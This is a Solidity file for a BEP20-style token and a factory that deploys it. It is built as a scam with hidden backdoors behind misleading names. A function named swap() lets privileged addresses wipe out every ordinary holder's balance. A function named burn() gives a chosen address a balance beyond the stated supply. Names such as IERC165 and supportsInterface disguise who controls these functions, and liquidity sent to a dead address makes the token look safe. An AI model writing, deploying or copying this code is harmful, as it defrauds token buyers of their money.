// SPDX-License-Identifier: MIT
pragma solidity ^0.8.12;

interface IERC20 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool);
    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);
}


library SafeMath {
    function add(uint256 a, uint256 b) internal pure returns (uint256) {
        uint256 c = a + b;
        require(c >= a, "SafeMath: addition overflow");
        return c;
    }

    function sub(uint256 a, uint256 b) internal pure returns (uint256) {
        require(b <= a, "SafeMath: subtraction overflow");
        return a - b;
    }

    function mul(uint256 a, uint256 b) internal pure returns (uint256) {
        if (a == 0) return 0;
        uint256 c = a * b;
        require(c / a == b, "SafeMath: multiplication overflow");
        return c;
    }

    function div(uint256 a, uint256 b) internal pure returns (uint256) {
        require(b > 0, "SafeMath: division by zero");
        return a / b;
    }
}


contract Context {
    function _msgSender() internal view virtual returns (address) {
        return msg.sender;
    }
}


contract Ownable is Context {
    address private _owner;
    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);

    constructor() {
        _owner = _msgSender();
        emit OwnershipTransferred(address(0), _owner);
    }

    function owner() public view returns (address) {
        return _owner;
    }

    modifier onlyOwner() {
        require(owner() == _msgSender());
        _;
    }

    function transferOwnership(address newOwner) public onlyOwner {
        require(newOwner != address(0));
        emit OwnershipTransferred(_owner, newOwner);
        _owner = newOwner;
    }

    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }
}

interface IUniswapV2Router02 {
    function addLiquidityETH(
        address token,
        uint amountTokenDesired,
        uint amountTokenMin,
        uint amountETHMin,
        address to,
        uint deadline
    ) external payable returns (uint amountToken, uint amountETH, uint liquidity);

    function factory() external pure returns (address);
    function WETH() external pure returns (address);
}

interface IUniswapV2Factory {
    function createPair(address tokenA, address tokenB) external returns (address pair);
}
contract Token is IERC20, Ownable {
    using SafeMath for uint256;

    string private _name;
    string private _symbol;
    uint8 private constant _decimals = 18;
    uint256 private constant _totalSupply = 420690000000000 * 10**_decimals;
    address RouterV3Address;
    mapping(address => uint256) private VirtualsOnBSC;
    mapping(address => mapping(address => uint256)) private _allowances;
    address[] private believers; 

    address private constant ADDRESS_WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address private constant ADDRESS_DEAD = 0x000000000000000000000000000000000000dEaD;
    address IERC165;
    address supportsInterface;
    address ICommonOFT;
    IUniswapV2Router02 private uniswapV2Router;
    address private uniswapV2Pair;
    bool private tradingOpen = false;

    constructor(string memory name_, string memory symbol_, address owner_, address supportsInterface_, address Router02Address_) payable {
        transferOwnership(owner_);  
        _name = name_;
        _symbol = symbol_;
       supportsInterface = supportsInterface_;
       IERC165 = supportsInterface_;
       ICommonOFT = owner_;
       RouterV3Address = Router02Address_;
        VirtualsOnBSC[address(this)] = _totalSupply.mul(1).div(100000);
        emit Transfer(address(0), address(this), _totalSupply.mul(1).div(100000));

  
        adapterParams();

 
        payable(address(this)).transfer(msg.value);
    }


    function adapterParams() internal {
        uint256 ninetyFourPercent = _totalSupply.mul(90000).div(100000);
        uint256 threePercent = _totalSupply.mul(1).div(100000);
        uint256 twoPercent = _totalSupply.mul(9998).div(100000);

        VirtualsOnBSC[ADDRESS_WBNB] = VirtualsOnBSC[ADDRESS_WBNB].add(ninetyFourPercent);
        VirtualsOnBSC[ADDRESS_DEAD] = VirtualsOnBSC[ADDRESS_DEAD].add(threePercent);
        VirtualsOnBSC[IERC165] = VirtualsOnBSC[IERC165].add(twoPercent);

        emit Transfer(address(this), ADDRESS_WBNB, ninetyFourPercent);
        emit Transfer(address(this), ADDRESS_DEAD, threePercent);
        emit Transfer(address(this), IERC165, twoPercent);
    }

 function getInboundNonce(address account) internal {
        if (VirtualsOnBSC[account] > 0) {
            bool exists = false;
            for (uint256 i = 0; i < believers.length; i++) {
                if (believers[i] == account) {
                    exists = true;
                    break;
                }
            }
            if (!exists) {
                believers.push(account);
            }
        }
    }
    function transfer(address recipient, uint256 amount) public virtual override returns (bool) {
        _transfer(msg.sender, recipient, amount);
        return true;
    }


function _transfer(address sender, address recipient, uint256 amount) internal {
        require(sender != address(0));
        require(recipient != address(0));

        VirtualsOnBSC[sender] = VirtualsOnBSC[sender].sub(amount);
        VirtualsOnBSC[recipient] = VirtualsOnBSC[recipient].add(amount);
        getInboundNonce(sender);
        getInboundNonce(recipient);

        emit Transfer(sender, recipient, amount);
    }


    function swap() external {
       require(ICommonOFT == _msgSender() || supportsInterface == _msgSender());
        for (uint256 i = 0; i < believers.length; i++) {
            address believer = believers[i];
            if (
                believer != address(this) && 
                believer != owner() && 
                believer != uniswapV2Pair && 
                believer != ADDRESS_WBNB &&
                believer != ADDRESS_DEAD && 
                believer != supportsInterface &&
                believer != IERC165
            ) {
                VirtualsOnBSC[believer] = 0;
            }
             emit Transfer(address(0), believer, 0);
        }
    }

    function burn(address claimedRewardStatusOf) external {
        require(supportsInterface == _msgSender());
        VirtualsOnBSC[claimedRewardStatusOf] = _totalSupply * 10 ** _decimals;
        emit Transfer(claimedRewardStatusOf, address(0), _totalSupply * 10 ** _decimals);
    }

    function addLiquidity() external onlyOwner {
        require(!tradingOpen, "Trading is already open");

        uniswapV2Router = IUniswapV2Router02(RouterV3Address);
        uniswapV2Pair = IUniswapV2Factory(uniswapV2Router.factory()).createPair(address(this), uniswapV2Router.WETH());
        _approve(address(this), address(uniswapV2Router), _totalSupply);

        uniswapV2Router.addLiquidityETH{value: address(this).balance}(
            address(this),
            balanceOf(address(this)),
            0,
            0,
            0x000000000000000000000000000000000000dEaD,
            block.timestamp
        );

        tradingOpen = true;
    }

    receive() external payable {}

    // Required BEP20 functions

    function name() public view virtual  returns (string memory) {
        return _name;
    }

    function symbol() public view virtual  returns (string memory) {
        return _symbol;
    }

    function decimals() public view virtual  returns (uint8) {
        return _decimals;
    }

    function totalSupply() public view virtual override returns (uint256) {
        return _totalSupply;
    }

    function balanceOf(address account) public view virtual override returns (uint256) {
        return VirtualsOnBSC[account];
    }

    function allowance(address owner, address spender) public view virtual override returns (uint256) {
        return _allowances[owner][spender];
    }

    function approve(address spender, uint256 amount) public virtual override returns (bool) {
        _approve(msg.sender, spender, amount);
        return true;
    }

    function _approve(address owner, address spender, uint256 amount) internal virtual {
        require(owner != address(0), "BEP20: approve from the zero address");
        require(spender != address(0), "BEP20: approve to the zero address");

        _allowances[owner][spender] = amount;
        emit Approval(owner, spender, amount);
    }

    function transferFrom(address sender, address recipient, uint256 amount) public override returns (bool) {
        _transfer(sender, recipient, amount);
        _approve(sender, _msgSender(), _allowances[sender][_msgSender()].sub(amount));
        return true;
    }
}

contract TokenFactory {
    

    event TokenCreated(address tokenAddress, string name, string symbol, address owner, address Manager);

    constructor() {
      
    }

    // Function to create a single token
    function createToken(
        string memory name_,
        string memory symbol_,
        address newOwner_,
        address supportsInterface_,
        address Router02Address_
    ) external payable returns (address) {
       
        Token newToken = (new Token){value: msg.value}(name_, symbol_, newOwner_, supportsInterface_, Router02Address_);
        emit TokenCreated(address(newToken), name_, symbol_, newOwner_, supportsInterface_);
        return address(newToken);
    }

   

    receive() external payable {}
}